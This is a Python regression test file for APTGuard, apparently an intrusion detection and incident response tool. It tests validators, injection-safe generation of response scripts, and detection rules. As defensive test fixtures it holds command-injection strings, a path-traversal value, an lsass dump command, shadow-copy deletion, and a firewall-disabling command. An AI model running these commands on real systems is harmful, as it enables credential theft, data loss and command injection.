# -*- coding: utf-8 -*-
"""APTGuard 回归测试: 处置参数校验 / 脚本注入防护 / 检测模型修正。
运行: python -m unittest discover -s tests -v
不依赖 Windows / scapy / flask, 可在任意平台执行。"""
import os
import sys
import tempfile
import unittest
from collections import deque
from pathlib import Path

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from aptguard import util
from aptguard import execute as ex
from aptguard import threat
from aptguard import analyzer
from aptguard.flows import FlowTable, canonical_key
from aptguard.dns import DnsTracker
from aptguard.config import Config, DEFAULT_CONFIG

HOST = "192.168.1.10"
NOW = 1700000000.0


def make_flow(table, src, dst, sport, dport, proto="TCP", nbytes=1000,
              out=0, last=NOW, ts=None, ts_src=None, ts_dst=None, process=""):
    key = canonical_key(proto, src, sport, dst, dport)
    f = {"key": "|".join(str(x) for x in key), "proto": proto,
         "src_ip": src, "src_port": sport, "dst_ip": dst, "dst_port": dport,
         "packets": 1, "bytes": nbytes, "bytes_out": out,
         "bytes_src": out, "bytes_dst": 0,
         "first": last, "last": last, "syn": 0, "fin": 0, "rst": 0, "psh": 0,
         "pid": None, "process": process, "tags": [], "ioc": False,
         "ts": deque(ts if ts is not None else [last]),
         "ts_src": deque(ts_src if ts_src is not None else [last]),
         "ts_dst": deque(ts_dst if ts_dst is not None else [])}
    if src in table.host_ips and dst not in table.host_ips:
        f["local_ip"], f["local_port"] = src, sport
        f["remote_ip"], f["remote_port"] = dst, dport
    elif dst in table.host_ips and src not in table.host_ips:
        f["local_ip"], f["local_port"] = dst, dport
        f["remote_ip"], f["remote_port"] = src, sport
    table.flows[key] = f
    return f


def new_table():
    t = FlowTable()
    t.set_host_ips({HOST})
    return t


def new_config():
    return Config(root=tempfile.mkdtemp())


def titles(findings):
    return [f["title"] for f in findings]


class TestValidators(unittest.TestCase):
    def test_valid_ip(self):
        for good in ("1.2.3.4", "1.2.3.4-1.2.3.9", "1.2.3.4,5.6.7.8", "0.0.0.0", "255.255.255.255"):
            self.assertTrue(ex._valid_ip(good), good)
        for bad in ("-h", "999.1.1.1", "1.2.3.4;calc", "1.2.3", "1.2.3.4-",
                    "1.2.3.4 & calc", "", "1.2.3.256", "abc"):
            self.assertFalse(ex._valid_ip(bad), bad)

    def test_bat_q(self):
        self.assertEqual(threat._bat_q("C:\\a b\\x.exe"), '"C:\\a b\\x.exe"')
        for bad in ('a"b', "a&b", "a|b", "a<b", "a>b", "a%b", "a^b", "a\nb", "a\rb"):
            self.assertIsNone(threat._bat_q(bad), bad)

    def test_wmi_name(self):
        self.assertEqual(ex._wmi_name("CommandLineEventConsumer:WinEvent"), "WinEvent")
        self.assertEqual(ex._wmi_name("Good Name-1.2"), "Good Name-1.2")
        for bad in ("a';calc", 'a"b', "a$(x)", "a`b", "a;b", "a|b", ""):
            self.assertEqual(ex._wmi_name(bad), "", bad)

    def test_parse_command_path(self):
        self.assertEqual(util.parse_command_path('"C:\\x\\a.exe" -s'), "C:\\x\\a.exe")
        self.assertEqual(util.parse_command_path("C:\\x\\a.exe -s"), "C:\\x\\a.exe")


class TestScriptInjection(unittest.TestCase):
    def _script(self, findings, fmt="bat"):
        return threat.generate_response_script(findings, fmt)

    def test_reg_value_name_injection_skipped(self):
        payload = 'x" & calc & "'
        f = threat.finding("high", "t", "T1547.001", evidence=["e"],
                           actions=[threat._act("del_reg_value", "d",
                                                key=r"HKLM\Software\Microsoft\Windows\CurrentVersion\Run",
                                                name=payload)])
        for fmt in ("bat", "ps1"):
            s = self._script([f], fmt)
            self.assertNotIn("calc", s)
            self.assertIn("[已跳过]", s)

    def test_raw_commands_not_embedded(self):
        # 4688 命令行攻击者可控, 旧版原样嵌入 bat 造成注入; 现在不应出现在脚本中
        payload = 'wmic process where "commandline=\'a" & calc & "\'" delete'
        f = threat.finding("high", "t", "T1059.001", evidence=["e"], commands=[payload])
        for fmt in ("bat", "ps1"):
            s = self._script([f], fmt)
            self.assertNotIn("calc", s)
            self.assertNotIn("wmic", s)

    def test_restore_winlogon_field_whitelist(self):
        f = threat.finding("high", "t", "T1547.004", evidence=["e"],
                           actions=[threat._act("restore_winlogon", "d", field="Shell & calc")])
        s = self._script([f])
        self.assertNotIn("calc", s)
        ok = threat.finding("high", "t", "T1547.004", evidence=["e"],
                            actions=[threat._act("restore_winlogon", "d", field="Shell")])
        self.assertIn("explorer.exe", self._script([ok]))

    def test_del_user_spaces_quoted(self):
        f = threat.finding("high", "t", "T1136.001", evidence=["e"],
                           actions=[threat._act("del_user", "d", name="John Doe")])
        s = self._script([f])
        self.assertIn('net user "John Doe" /delete', s)

    def test_valid_action_still_generated(self):
        f = threat.finding("critical", "t", "T1071", evidence=["e"],
                           actions=[threat._act("block_ip_out", "d", ip="45.33.20.86")])
        s = self._script([f])
        self.assertIn("remoteip=45.33.20.86", s)

    def test_invalid_ip_action_skipped_both_formats(self):
        for bad in ("-h", "999.1.1.1", "1.2.3.4 & calc"):
            f = threat.finding("critical", "t", "T1071", evidence=["e"],
                               actions=[threat._act("block_ip_out", "d", ip=bad)])
            for fmt in ("bat", "ps1"):
                s = self._script([f], fmt)
                self.assertNotIn(bad, s)
                self.assertIn("[已跳过]", s)

    def test_ps1_uses_valid_syntax(self):
        # PS 无 rem / move /y / %VAR%, 必须换成 # / Move-Item / $env:
        acts = [
            threat._act("quarantine_file", "d", path="C:\\tmp\\evil.exe"),
            threat._act("del_host_line", "d", line="x"),
        ]
        f = threat.finding("high", "t", "T1562.001", evidence=["e"], actions=acts)
        s = self._script([f], "ps1")
        self.assertIn("Move-Item -Force", s)
        self.assertIn("$env:SystemDrive", s)
        self.assertNotIn("move /y", s)
        self.assertNotIn("rem ", s)
        self.assertIn("# (", s)  # del_host_line 用 # 注释

    def test_missing_param_reports_cleanly(self):
        # 直接验证 execute_action 的缺参分支(平台检查在前, 用 mock 绕过)
        orig_win, orig_run = ex.IS_WINDOWS, ex.run_cmd
        try:
            ex.IS_WINDOWS = True
            ex.run_cmd = lambda *a, **k: (0, "mocked")
            r = ex.execute_action("block_ip_out", {})
            self.assertFalse(r["ok"])
            self.assertIn("参数缺失", r["output"])
        finally:
            ex.IS_WINDOWS, ex.run_cmd = orig_win, orig_run


class TestAnalysisModel(unittest.TestCase):
    def test_exfil_counts_outbound_only(self):
        cfg = new_config()
        t = new_table()
        make_flow(t, HOST, "8.8.8.8", 50000, 443, nbytes=200 * 1024 * 1024, out=1024)
        fs = analyzer.analyze(t, DnsTracker(), cfg, cfg.iocs())
        self.assertNotIn("单会话大流量外传嫌疑", titles(fs))
        t2 = new_table()
        make_flow(t2, HOST, "8.8.8.8", 50000, 443, nbytes=200 * 1024 * 1024, out=200 * 1024 * 1024)
        fs2 = analyzer.analyze(t2, DnsTracker(), cfg, cfg.iocs())
        self.assertIn("单会话大流量外传嫌疑", titles(fs2))

    def test_lateral_time_window(self):
        cfg = new_config()
        t = new_table()
        make_flow(t, HOST, "8.8.8.8", 50000, 443, last=NOW)  # 时间锚点
        for i in range(12):
            make_flow(t, HOST, "192.168.1.%d" % (100 + i), 50000 + i, 445, last=NOW)
        fs = analyzer.analyze(t, DnsTracker(), cfg, cfg.iocs())
        self.assertTrue(any("横向" in x for x in titles(fs)))
        # 同样的横向连接但发生在窗口之外 -> 不应告警
        t2 = new_table()
        make_flow(t2, HOST, "8.8.8.8", 50000, 443, last=NOW)
        for i in range(12):
            make_flow(t2, HOST, "192.168.1.%d" % (100 + i), 50000 + i, 445, last=NOW - 10000)
        fs2 = analyzer.analyze(t2, DnsTracker(), cfg, cfg.iocs())
        self.assertFalse(any("横向" in x for x in titles(fs2)))

    def test_vertical_scan(self):
        cfg = new_config()
        t = new_table()
        for p in range(1000, 1040):
            make_flow(t, HOST, "8.8.8.8", 50000 + p, p, last=NOW)
        fs = analyzer.analyze(t, DnsTracker(), cfg, cfg.iocs())
        self.assertTrue(any("纵向" in x for x in titles(fs)))

    def test_dga_entropy_and_full_scan(self):
        cfg = new_config()
        dns = DnsTracker()
        import random
        rng = random.Random(7)
        for i in range(15):
            label = "".join(rng.choice("abcdefghijklmnopqrstuvwxyz") for _ in range(14))
            name = label + ".biz"
            dns.domains[name] = {"name": name, "base": "biz", "count": 1,
                                 "nxdomain": 1, "types": {}, "ips": set(), "txt": [],
                                 "first": NOW, "last": NOW, "max_label_len": 14,
                                 "max_entropy": util.entropy(label)}
        fs = analyzer.dns_findings(dns, cfg, [])
        self.assertTrue(any("DGA" in x for x in titles(fs)))
        # 低熵(手误/正常NXDOMAIN)不应判DGA
        dns2 = DnsTracker()
        for i in range(15):
            name = "aaaaaaaaaaaa%d.biz" % i
            dns2.domains[name] = {"name": name, "base": "biz", "count": 1,
                                  "nxdomain": 1, "types": {}, "ips": set(), "txt": [],
                                  "first": NOW, "last": NOW, "max_label_len": 15,
                                  "max_entropy": util.entropy(name.split(".")[0])}
        fs2 = analyzer.dns_findings(dns2, cfg, [])
        self.assertFalse(any("DGA" in x for x in titles(fs2)))

    def test_reverse_prefers_most_queried(self):
        dns = DnsTracker()
        dns.ip_domain_counts["1.2.3.4"] = {"evil.short.com": 1, "legit.example.com": 50}
        self.assertEqual(dns.reverse("1.2.3.4"), "legit.example.com")

    def test_reresolve_endpoints(self):
        t = new_table()
        f = make_flow(t, "8.8.8.8", HOST, 443, 50000, nbytes=900, out=700)
        # 模拟导入期方向缺失: 该流 canonical src=远端, 出站字节实际在 dst 方向
        f.pop("local_ip", None)
        f.pop("remote_ip", None)
        f["bytes_src"], f["bytes_dst"] = 200, 700
        t.reresolve_endpoints()
        self.assertEqual(f["local_ip"], HOST)
        self.assertEqual(f["remote_ip"], "8.8.8.8")
        self.assertEqual(f["bytes_out"], 700)  # 出站字节按推断主机重算, 非首包近似


class TestNewRules(unittest.TestCase):
    def _dns_rec(self, dns, name, base, count=1, ts=None, ent=1.0,
                 txt_len=0, nx=0, label_len=5):
        ts = ts or [NOW]
        dns.domains[name] = {
            "name": name, "base": base, "count": count, "nxdomain": nx,
            "types": {}, "ips": set(), "txt": [], "first": ts[0], "last": ts[-1],
            "max_label_len": label_len, "max_entropy": ent,
            "ts": deque(ts), "max_txt_len": txt_len,
        }

    def test_dns_beacon_detected(self):
        cfg = new_config()
        dns = DnsTracker()
        # 固定60秒周期查询同一短域名, 持续>120秒
        ts = [NOW + i * 60 for i in range(15)]
        self._dns_rec(dns, "c2.example.org", "example.org", count=15, ts=ts, ent=1.0)
        fs = analyzer.dns_findings(dns, cfg, [])
        self.assertTrue(any("DNS C2心跳" in f["title"] for f in fs))

    def test_dns_beacon_ignores_irregular(self):
        cfg = new_config()
        dns = DnsTracker()
        # 随机间隔(高抖动)不应判心跳
        import random
        rng = random.Random(1)
        t, ts = NOW, []
        for _ in range(15):
            t += rng.randint(5, 300)
            ts.append(t)
        self._dns_rec(dns, "rand.example.org", "example.org", count=15, ts=ts)
        fs = analyzer.dns_findings(dns, cfg, [])
        self.assertFalse(any("DNS C2心跳" in f["title"] for f in fs))

    def test_large_txt_tunnel_detected(self):
        cfg = new_config()
        dns = DnsTracker()
        # 短标签但单个TXT响应很大(载荷外传)
        dns.domains["a.exfil.com"] = {
            "name": "a.exfil.com", "base": "exfil.com", "count": 3, "nxdomain": 0,
            "types": {"TXT": 3}, "ips": set(), "txt": ["x" * 190],
            "first": NOW, "last": NOW, "max_label_len": 1, "max_entropy": 0.5,
            "ts": deque([NOW] * 3), "max_txt_len": 190,
        }
        fs = analyzer.dns_findings(dns, cfg, [])
        self.assertTrue(any("DNS隧道" in f["title"] for f in fs))

    def test_short_label_tunnel_detected(self):
        cfg = new_config()
        dns = DnsTracker()
        import random
        rng = random.Random(3)
        names = []
        for i in range(45):
            label = "".join(rng.choice("abcdefghijklmnopqrstuvwxyz0123456789") for _ in range(8))
            name = label + ".tun.com"
            names.append(name)
            self._dns_rec(dns, name, "tun.com", count=1, ent=util.entropy(label), label_len=8)
        fs = analyzer.dns_findings(dns, cfg, [])
        self.assertTrue(any("短标签DNS隧道" in f["title"] for f in fs))

    def test_low_and_slow_exfil_detected(self):
        cfg = new_config()
        t = new_table()
        # 单会话都低于100MB, 但10个会话聚合到同一目标达80MB
        for i in range(10):
            make_flow(t, HOST, "8.8.4.4", 50000 + i, 443,
                      nbytes=8 * 1024 * 1024, out=8 * 1024 * 1024, last=NOW + i * 30)
        fs = analyzer.analyze(t, DnsTracker(), cfg, cfg.iocs())
        titles = [f["title"] for f in fs]
        self.assertTrue(any("低速分片外传" in x for x in titles))
        self.assertFalse(any("单会话大流量外传" in x for x in titles))

    def test_syn_scan_detected(self):
        cfg = new_config()
        t = new_table()
        # 单目标10个端口, 每个流大量RST(高RST率), 端口数未达纵向阈值30
        for p in range(1000, 1010):
            f = make_flow(t, HOST, "8.8.8.8", 50000 + p, p, last=NOW, nbytes=100)
            f["rst"], f["packets"] = 3, 4
        fs = analyzer.analyze(t, DnsTracker(), cfg, cfg.iocs())
        self.assertTrue(any("SYN半开扫描" in f["title"] for f in fs))

    def test_off_hours_rdp_login_detected(self):
        cfg = new_config()
        from aptguard.threat import analyze_system
        sysdata = {
            "supported": True,
            "events": {"rdp_logons": [
                {"time": "2026-11-23 03:15:00", "src_ip": "45.1.1.1", "user": "admin"},
            ]},
            "processes": [], "autostart": {}, "security": {},
        }
        fs = analyze_system(sysdata, cfg.iocs(), cfg)
        self.assertTrue(any("非工作时间RDP登录" in f["title"] for f in fs))
        # 工作时间登录不报
        sysdata["events"]["rdp_logons"][0]["time"] = "2026-11-23 14:15:00"
        fs2 = analyze_system(sysdata, cfg.iocs(), cfg)
        self.assertFalse(any("非工作时间RDP登录" in f["title"] for f in fs2))


class TestDetectionCorrectness(unittest.TestCase):
    def test_ioc_domain_on_shared_ip(self):
        # 恶意域名不是共享IP的主域名时也必须命中(旧版只查reverse主域名->漏报)
        cfg = new_config()
        dns = DnsTracker()
        dns.ip_domains["1.2.3.4"] = {"normal-cdn.com", "evil.com"}
        dns.ip_domain_counts["1.2.3.4"] = {"normal-cdn.com": 100, "evil.com": 1}
        t = new_table()
        make_flow(t, HOST, "1.2.3.4", 50000, 443, last=NOW)
        cfg.save_iocs({"domains": ["evil.com"]})
        fs = analyzer.analyze(t, dns, cfg, cfg.iocs())
        self.assertTrue(any("IOC域名" in f["title"] for f in fs))

    def test_dedup_same_target_multi_flows(self):
        # 同一目标的多条大流量会话应合并为1条(去重键不应被ev0拆开)
        from aptguard.server import AppState
        from aptguard.capture import CaptureEngine
        cfg = new_config()
        t, dns = new_table(), DnsTracker()
        eng = CaptureEngine(t, dns)
        t.set_host_ips({HOST})
        st = AppState(cfg, t, dns, eng)
        for i in range(3):
            make_flow(t, HOST, "5.5.5.5", 50000 + i, 443,
                      nbytes=150 * 1024 * 1024, out=150 * 1024 * 1024, last=NOW + i)
        fs = st.all_findings()
        self.assertEqual(sum("单会话大流量外传" in f["title"] for f in fs), 1)

    def test_inbound_scan_not_reported_as_outbound(self):
        # 外部扫本机40端口: 不应报成"本机纵向扫描"
        cfg = new_config()
        t = new_table()
        for p in range(1000, 1040):
            make_flow(t, "6.6.6.6", HOST, 40000 + p, p, last=NOW)
        fs = analyzer.analyze(t, DnsTracker(), cfg, cfg.iocs())
        self.assertFalse(any("纵向" in f["title"] for f in fs))
        # 本机主动扫仍应报
        t2 = new_table()
        for p in range(1000, 1040):
            make_flow(t2, HOST, "8.8.8.8", 40000 + p, p, last=NOW)
        fs2 = analyzer.analyze(t2, DnsTracker(), cfg, cfg.iocs())
        self.assertTrue(any("纵向" in f["title"] for f in fs2))


class TestFalsePositiveFixes(unittest.TestCase):
    def test_dns_fast_poll_not_beacon(self):
        cfg = new_config()
        dns = DnsTracker()
        ts = [NOW + i * 2 for i in range(150)]  # 2s周期(低于beacon_min_interval=5)
        dns.domains["ping.example.org"] = {
            "name": "ping.example.org", "base": "example.org", "count": 150,
            "nxdomain": 0, "types": {}, "ips": set(), "txt": [],
            "first": ts[0], "last": ts[-1], "max_label_len": 4,
            "max_entropy": 2.0, "ts": deque(ts), "max_txt_len": 0}
        fs = analyzer.dns_findings(dns, cfg, [])
        self.assertFalse(any("DNS C2心跳" in f["title"] for f in fs))
        # 合法周期(60s)仍应报
        dns.domains["c2.example.org"] = dict(
            dns.domains["ping.example.org"],
            name="c2.example.org", ts=deque([NOW + i * 60 for i in range(150)]))
        fs2 = analyzer.dns_findings(dns, cfg, [])
        self.assertTrue(any("DNS C2心跳" in f["title"] for f in fs2))

    def test_cdn_short_subdomains_not_tunnel(self):
        cfg = new_config()
        dns = DnsTracker()
        for i in range(50):
            lab = "img%d" % i  # 短标签(长度3-5), 典型CDN对象名
            n = lab + ".cdn.example.net"
            dns.domains[n] = {
                "name": n, "base": "example.net", "count": 2, "nxdomain": 0,
                "types": {}, "ips": set(), "txt": [], "first": NOW, "last": NOW,
                "max_label_len": len(lab), "max_entropy": util.entropy(lab),
                "ts": deque([NOW]), "max_txt_len": 0}
        fs = analyzer.dns_findings(dns, cfg, [])
        self.assertFalse(any("短标签" in f["title"] for f in fs))

    def test_burst_upload_not_low_and_slow(self):
        cfg = new_config()
        t = new_table()
        # 10个会话瞬时并发(同一秒)到同目标, 累计80MB -> 不是低速分片, 不报
        for i in range(10):
            make_flow(t, HOST, "9.9.9.9", 50000 + i, 443,
                      nbytes=8 * 1024 * 1024, out=8 * 1024 * 1024, last=NOW)
        fs = analyzer.analyze(t, DnsTracker(), cfg, cfg.iocs())
        self.assertFalse(any("低速分片外传" in f["title"] for f in fs))
        # 同样字节分散在300秒 -> 应报
        t2 = new_table()
        for i in range(10):
            make_flow(t2, HOST, "9.9.9.9", 50000 + i, 443,
                      nbytes=8 * 1024 * 1024, out=8 * 1024 * 1024, last=NOW + i * 30)
        fs2 = analyzer.analyze(t2, DnsTracker(), cfg, cfg.iocs())
        self.assertTrue(any("低速分片外传" in f["title"] for f in fs2))


class TestCrossModule(unittest.TestCase):
    def test_family_generic_ttp_not_noise(self):
        from aptguard import family_db
        # 通用TTP(T1071.001被24家族共用)不应单独触发家族关联
        f = {"id": "x", "title": "t", "description": "", "evidence": ["目标: 1.2.3.4"],
             "attack": {"id": "T1071.001"}, "severity": "high", "commands": []}
        self.assertNotIn("x", family_db.match_families([f]))
        # 专属特征词仍应命中
        f2 = dict(f, description="检测到 mimilib 加载")
        self.assertIn("x", family_db.match_families([f2]))

    def test_family_commands_pollution_blocked(self):
        from aptguard import family_db
        # commands 含攻击者可控数据, 埋关键词不得污染关联
        f = {"id": "pollute", "title": "普通告警", "description": "无特征",
             "evidence": ["目标: 1.1.1.1"], "attack": {"id": ""},
             "severity": "high", "commands": ["cobalt strike gh0st apt28"]}
        self.assertNotIn("pollute", family_db.match_families([f]))

    def test_exfil_dedup_single_vs_aggregate(self):
        cfg = new_config()
        t = new_table()
        # 同一目标: 1条大会话 + 6条小会话聚合也超阈值 -> 只报单会话大流量, 不重复
        make_flow(t, HOST, "9.9.9.9", 50000, 443, nbytes=200 * 1024 * 1024,
                  out=200 * 1024 * 1024, last=NOW)
        for i in range(6):
            make_flow(t, HOST, "9.9.9.9", 51000 + i, 443,
                      nbytes=10 * 1024 * 1024, out=10 * 1024 * 1024, last=NOW + i * 30)
        fs = analyzer.analyze(t, DnsTracker(), cfg, cfg.iocs())
        titles = [f["title"] for f in fs]
        self.assertEqual(sum("外传" in x for x in titles), 1)

    def test_beacon_separates_by_process(self):
        cfg = new_config()
        t = new_table()
        # 两个进程连同一目标: 一个规律心跳, 一个随机下载。
        # 混合时间戳会拉高CV漏报; 分组后应仍检出心跳
        hb = [NOW + i * 30 for i in range(15)]
        make_flow(t, HOST, "7.7.7.7", 50000, 443, last=hb[-1], ts=hb, ts_src=hb, process="beacon.exe")
        import random
        rng = random.Random(5)
        ts_b = sorted(NOW + rng.randint(0, 450) for _ in range(15))
        make_flow(t, HOST, "7.7.7.7", 50001, 443, last=ts_b[-1], ts=ts_b, ts_src=ts_b, process="browser.exe")
        fs = analyzer.analyze(t, DnsTracker(), cfg, cfg.iocs())
        self.assertTrue(any("C2回连" in f["title"] for f in fs))


class TestIntelAndCorrelation(unittest.TestCase):
    def test_ioc_meta_roundtrip_and_expiry(self):
        from aptguard.config import Config
        import tempfile
        c = Config(root=tempfile.mkdtemp())
        c.save_iocs({"domains": [
            {"value": "evil.com", "confidence": 90, "source": "otx",
             "family": "cobaltstrike", "expires": "2027-01-01"},
            {"value": "expired.com", "expires": "2020-01-01"},
            "plain.com",
        ]})
        self.assertEqual(c.iocs()["domains"], ["evil.com", "plain.com"])
        self.assertEqual(c.ioc_meta("evil.com")["family"], "cobaltstrike")
        self.assertIsNone(c.ioc_meta("expired.com"))

    def test_feed_parsers(self):
        from aptguard import intel_feed
        plain = intel_feed.parse("1.2.3.4\nevil.example.com\n" + "a" * 64, "plain")
        self.assertEqual(len(plain["ips"]), 1)
        self.assertEqual(len(plain["domains"]), 1)
        self.assertEqual(len(plain["file_hashes"]), 1)
        otx = intel_feed.parse({"pulses": [{"name": "APT28", "indicators": [
            {"indicator": "evil.otx.com", "type": "Domain", "tags": ["c2"]},
            {"indicator": "5.6.7.8", "type": "IPv4"},
        ]}]}, "otx")
        self.assertEqual(otx["domains"][0]["family"], "APT28")
        self.assertEqual(otx["ips"][0]["source"], "otx")

    def test_feed_import_ignores_demo_iocs(self):
        from aptguard import intel_feed
        import tempfile
        c = Config(root=tempfile.mkdtemp())
        c.demo_iocs = {"domains": ["demo-only.evil.com"]}
        # iocs_full 含演示IOC, iocs_disk 不含
        self.assertIn("demo-only.evil.com", c.iocs()["domains"])
        self.assertNotIn("demo-only.evil.com", [d["value"] for d in c.iocs_disk()["domains"]])
        parsed = intel_feed.parse("real.evil.com", "plain")
        merged = intel_feed.merge_into(c.iocs_disk(), parsed)
        c.save_iocs(merged)
        # 保存后重新构造(模拟重启), 持久化数据里不应有演示IOC
        c2 = Config(root=c.config_path.parent)
        self.assertNotIn("demo-only.evil.com", c2.iocs()["domains"])
        self.assertIn("real.evil.com", c2.iocs()["domains"])

    def test_intel_lookup_privacy_block(self):
        from aptguard import intel_lookup
        c = new_config()
        for v in ("192.168.1.1", "127.0.0.1", "10.0.0.1", "pc-001", "evil.local"):
            r = intel_lookup.lookup("ip", v, c)
            self.assertTrue(r["blocked"], v)
            self.assertFalse(r["queried"], v)

    def test_family_score_and_evidence(self):
        from aptguard import family_db
        f = {"id": "scoretest", "title": "PowerShell下载执行", "description": "mimikatz 痕迹",
             "evidence": ["目标: 1.2.3.4"], "attack": {"id": "T1059.001"},
             "severity": "critical", "commands": []}
        hits = family_db.match_families([f])
        self.assertIn("scoretest", hits)
        self.assertTrue(all(h["score"] >= family_db.FAMILY_MIN_SCORE for h in hits["scoretest"]))
        self.assertTrue(all(h.get("evidence") for h in hits["scoretest"]))

    def test_builtin_enrich_offline_and_fast(self):
        from aptguard import ir_intel
        # 纯内存查表, 不联网: 命中家族/标签/置信度
        m = ir_intel.lookup("domain", "pool.minexmr.com")
        self.assertEqual(m["family"], "miner")
        self.assertIn("miner", m["tags"])
        self.assertEqual(m["source"], "builtin")
        self.assertIsNone(ir_intel.lookup("domain", "www.microsoft.com"))
        # TLD加成(低置信, 不单独判恶意)
        t = ir_intel.lookup("domain", "random.xyz")
        self.assertEqual(t["confidence"], 30)
        # 告警富化只加成不覆盖
        f = {"id": "e", "intel": {"domains": ["cdn.ads-delivery.top"]}}
        ir_intel.enrich_finding(f)
        self.assertEqual(f["intel"]["builtin_family"], "cobaltstrike")
        self.assertIn("c2", f["tags"])

    def test_parallel_collection_and_rapid(self):
        import time
        from aptguard.collectors import system
        orig = (system.IS_WINDOWS, system.is_admin, system.host_info,
                system.processes, system.events, system.registry, system.startup)
        try:
            system.IS_WINDOWS = True
            system.is_admin = lambda: True
            system.host_info = lambda: {"name": "t", "ips": []}
            import types
            def slow(name, d):
                return lambda: {"tag": name}
            system.processes = types.SimpleNamespace(
                get_processes_connections=lambda rapid=False: {"processes": [], "connections": [], "port_map": []})
            system.events = types.SimpleNamespace(collect=lambda cfg: {"errors": []})
            system.registry = types.SimpleNamespace(collect=lambda rapid=False: {})
            system.startup = types.SimpleNamespace(collect=lambda: {"prefetch": ["x"]})
            # 并行: 四路各0.15s, 总耗时应≈0.2s而非0.6s
            def delayed(name, d):
                def f(*a, **k):
                    time.sleep(d)
                    return {"tag": name}
                return f
            system.processes.get_processes_connections = delayed("p", 0.15)
            system.events.collect = delayed("e", 0.15)
            system.registry.collect = delayed("r", 0.15)
            system.startup.collect = delayed("s", 0.15)
            cfg = new_config()
            t0 = time.time()
            out = system.collect_all(cfg, None, None)
            self.assertLess(time.time() - t0, 0.5)
            # rapid: 跳过prefetch(应为空), 走轻量startup
            cfg.set_section("collect", dict(cfg.get("collect", {}), rapid=True))
            out2 = system.collect_all(cfg, None, None)
            self.assertEqual(out2["security"]["prefetch"], [])
        finally:
            (system.IS_WINDOWS, system.is_admin, system.host_info,
             system.processes, system.events, system.registry, system.startup) = orig

    def test_correlation_builds_chains(self):
        from aptguard import correlation
        from aptguard.threat import finding
        import time
        now = time.time()
        fs = [
            finding("high", "执行", "T1059.001", evidence=["用户: admin"],
                    intel={"process": ["svch0st.exe"]}),
            finding("critical", "持久化", "T1547.001", evidence=["名称: RunKey"],
                    intel={"process": ["svch0st.exe"]}),
            finding("high", "C2", "T1071.001", evidence=["目标: 8.8.8.8"],
                    intel={"domains": ["evil.com"]}),
        ]
        for f in fs:
            f["time"] = now
        chains = correlation.build_chains(fs, new_config())
        self.assertTrue(chains)
        self.assertGreaterEqual(len(chains[0]["stages"]), 2)
        self.assertIn("score", chains[0])


class TestExtendedRules(unittest.TestCase):
    def _sys(self, proc_create=None, powershell=None, new_users=None, group_adds=None, services=None):
        from aptguard.threat import analyze_system
        return {
            "supported": True,
            "processes": [], "autostart": {},
            "events": {
                "proc_create": proc_create or [], "powershell": powershell or [],
                "new_users": new_users or [], "group_adds": group_adds or [],
                "service_installs": services or [],
            },
        }

    def test_credential_dump_rule(self):
        from aptguard.threat import analyze_system
        cfg = new_config()
        sysd = self._sys(proc_create=[{"time": NOW, "cmdline":
            "rundll32.exe C:\\windows\\system32\\comsvcs.dll, MiniDump 624 C:\\temp\\lsass.dmp full",
            "process": "rundll32.exe", "pid": 1234}])
        fs = analyze_system(sysd, cfg.iocs(), cfg)
        self.assertTrue(any("凭据转储" in f["title"] for f in fs))

    def test_ransomware_rule(self):
        from aptguard.threat import analyze_system
        cfg = new_config()
        sysd = self._sys(proc_create=[{"time": NOW, "cmdline":
            "vssadmin.exe delete shadows /all /quiet", "process": "vssadmin.exe", "pid": 9}])
        fs = analyze_system(sysd, cfg.iocs(), cfg)
        self.assertTrue(any("勒索软件" in f["title"] for f in fs))

    def test_webshell_rule(self):
        from aptguard.threat import analyze_system
        cfg = new_config()
        sysd = self._sys(proc_create=[{"time": NOW, "parent": "w3wp.exe",
            "process": "cmd.exe", "cmdline": "cmd.exe /c whoami", "pid": 77}])
        fs = analyze_system(sysd, cfg.iocs(), cfg)
        self.assertTrue(any("WebShell" in f["title"] for f in fs))

    def test_defense_evasion_rule(self):
        from aptguard.threat import analyze_system
        cfg = new_config()
        sysd = self._sys(powershell=[{"time": NOW, "text":
            "netsh advfirewall set allprofiles state off"}])
        fs = analyze_system(sysd, cfg.iocs(), cfg)
        self.assertTrue(any("防御规避" in f["title"] for f in fs))


class TestDegradeFallback(unittest.TestCase):
    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp())
        self.old_paths = (ex.DATA_DIR, ex.AUDIT_PATH, ex.MANIFEST_PATH)
        ex.DATA_DIR = self.tmp
        ex.AUDIT_PATH = self.tmp / "action_log.json"
        ex.MANIFEST_PATH = self.tmp / "quarantine_manifest.json"

    def tearDown(self):
        ex.DATA_DIR, ex.AUDIT_PATH, ex.MANIFEST_PATH = self.old_paths

    def _exec_with_mock(self, action, params, fail_first_n=1):
        """让前N次命令失败(模拟删除被拒绝), 后续命令成功(模拟降级生效)。"""
        orig_win, orig_run = ex.IS_WINDOWS, ex.run_cmd
        calls = []
        counter = {"n": 0}
        try:
            ex.IS_WINDOWS = True
            def fake_run(cmd, *a, **k):
                calls.append(cmd)
                counter["n"] += 1
                return (1 if counter["n"] <= fail_first_n else 0, "mocked")
            ex.run_cmd = fake_run
            r = ex.execute_action(action, params)
            return r, calls
        finally:
            ex.IS_WINDOWS, ex.run_cmd = orig_win, orig_run

    def test_reg_value_degrade_empties_value(self):
        r, calls = self._exec_with_mock(
            "del_reg_value",
            {"key": r"HKLM\Software\Microsoft\Windows\CurrentVersion\Run", "name": "Evil"})
        self.assertTrue(r["ok"])
        self.assertTrue(r.get("degraded"))
        adds = [c for c in calls if c[0] == "reg" and "add" in c]
        self.assertTrue(adds)
        self.assertIn("", adds[-1])  # reg add ... /d "" /f

    def test_ifeo_degrade_blocks_traversal(self):
        evil = r"..\..\Software\Microsoft\Windows NT\CurrentVersion\Run"
        r, calls = self._exec_with_mock("del_ifeo", {"key": evil})
        # 删除与降级都必须拒绝路径穿越, 不能产生任何reg add
        self.assertFalse(r["ok"])
        self.assertFalse(any(c[0] == "reg" and "add" in c for c in calls))

    def test_del_user_degrade_respects_sid(self):
        orig = ex._user_sid
        try:
            ex._user_sid = lambda n: "S-1-5-21-1-2-3-500"  # 内置Administrator SID
            r, calls = self._exec_with_mock("del_user", {"name": "RenamedAdmin"})
            self.assertFalse(r["ok"])
            self.assertFalse(any(c[0] == "net" and "user" in c for c in calls))
        finally:
            ex._user_sid = orig

    def test_task_degrade_to_disable(self):
        # task_delete 先 change 再 delete, 两次都失败才触发降级
        r, calls = self._exec_with_mock("task_delete", {"name": "EvilTask"}, fail_first_n=2)
        self.assertTrue(r["ok"])
        self.assertTrue(r.get("degraded"))
